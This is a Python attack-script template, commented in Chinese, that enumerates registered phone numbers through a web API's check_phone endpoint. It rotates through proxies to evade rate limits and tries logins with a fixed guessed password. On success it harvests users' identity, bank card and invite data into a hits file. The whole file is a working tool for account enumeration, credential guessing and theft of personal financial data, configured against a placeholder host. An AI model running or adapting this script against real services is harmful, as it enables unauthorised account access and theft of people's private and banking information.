#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""oracle 枚举器模板：只改 CONFIG 段。
要点：每个代理打满预算即换；逐条落盘 + state 游标断点续；命中走收割链。
"""
import json, os, subprocess, time
import requests, urllib3
urllib3.disable_warnings()

CONFIG = {
    "base": "https://target.example",
    "oracle_path": "/api/index/check_phone",
    "oracle_body": lambda v: {"phone": v},
    "is_registered": lambda j: j.get("code") == 0,   # 校准后改这里
    "login_path": "/api/index/login",
    "login_body": lambda v: {"phone": v, "password": "998877"},
    "harvest": ["/api/user/authinfo", "/api/user/bankcardinfo", "/api/user/inviteinfo"],
    "targets": [("136", "7893")],          # (前缀, 后缀)，中间 4 位枚举 0000-9999
    "proxies_file": "/root/cases/CASE/proxies/cn_clean_now.txt",
    "proxy_hunt": "/root/cases/CASE/cn_proxy_hunt.py",
    "out": "/root/cases/CASE/oracle_hits.json",
    "state": "/root/cases/CASE/oracle_state.json",
    "log": "/root/cases/CASE/oracle.log",
}
H = {"User-Agent": "Mozilla/5.0 Chrome/126.0", "Content-Type": "application/json"}


def log(m):
    line = time.strftime("%m-%d %H:%M:%S ") + str(m)
    print(line, flush=True)
    with open(CONFIG["log"], "a") as f:
        f.write(line + "\n")


def jp(t):
    try:
        return json.loads(t.lstrip("\ufeff"))
    except Exception:
        return {}


def proxies():
    try:
        return [l.strip() for l in open(CONFIG["proxies_file"]) if l.strip()]
    except Exception:
        return []


def hunt():
    try:
        subprocess.run(["/root/.venvs/pentest/bin/python", CONFIG["proxy_hunt"]], timeout=240, capture_output=True)
    except Exception:
        pass
    return proxies()


def call(path, body, px):
    p = {"http": "http://" + px, "https": "http://" + px}
    r = requests.post(CONFIG["base"] + path, json=body, headers=H, proxies=p, timeout=10, verify=False)
    return jp(r.text)


def check(v, px):
    try:
        d = call(CONFIG["oracle_path"], CONFIG["oracle_body"](v), px)
        if CONFIG["is_registered"](d):
            return True
        if d.get("code") is not None:
            return False
    except Exception:
        pass
    return None


def harvest(v):
    tk = None
    for px in proxies()[:8]:
        try:
            d = call(CONFIG["login_path"], CONFIG["login_body"](v), px)
            dat = d.get("data")
            tk = dat.get("token") if isinstance(dat, dict) else None
            if tk:
                break
        except Exception:
            pass
    out = {"value": v, "token": bool(tk)}
    if not tk:
        return out
    for ep in CONFIG["harvest"]:
        for px in proxies()[:4]:
            try:
                d = call(ep, {"token": tk}, px)
                if d.get("code") is not None:
                    out[ep.rsplit("/", 1)[-1]] = d.get("data")
                    break
            except Exception:
                pass
    return out


def main():
    hits = json.load(open(CONFIG["out"])) if os.path.exists(CONFIG["out"]) else []
    st = json.load(open(CONFIG["state"])) if os.path.exists(CONFIG["state"]) else {"ti": 0, "n": 0}
    pl, pi = proxies(), 0
    ti, n = st.get("ti", 0), st.get("n", 0)
    log("start ti=%d n=%d proxies=%d" % (ti, n, len(pl)))
    while ti < len(CONFIG["targets"]):
        pre, suf = CONFIG["targets"][ti]
        while n < 10000:
            if pi >= len(pl):
                pl = hunt()
                pi = 0
                if not pl:
                    time.sleep(60)
                    continue
            px = pl[pi]
            pi += 1
            v = "%s%04d%s" % (pre, n, suf)
            res = check(v, px)
            if res is None:
                continue
            if res:
                log("HIT %s" % v)
                hits.append(harvest(v))
                json.dump(hits, open(CONFIG["out"], "w"), ensure_ascii=False, indent=1)
            n += 1
            if n % 20 == 0:
                json.dump({"ti": ti, "n": n}, open(CONFIG["state"], "w"))
                log("ti=%d %d/10000" % (ti, n))
        ti += 1
        n = 0
        json.dump({"ti": ti, "n": n}, open(CONFIG["state"], "w"))
    log("DONE hits=%d" % len(hits))


if __name__ == "__main__":
    main()
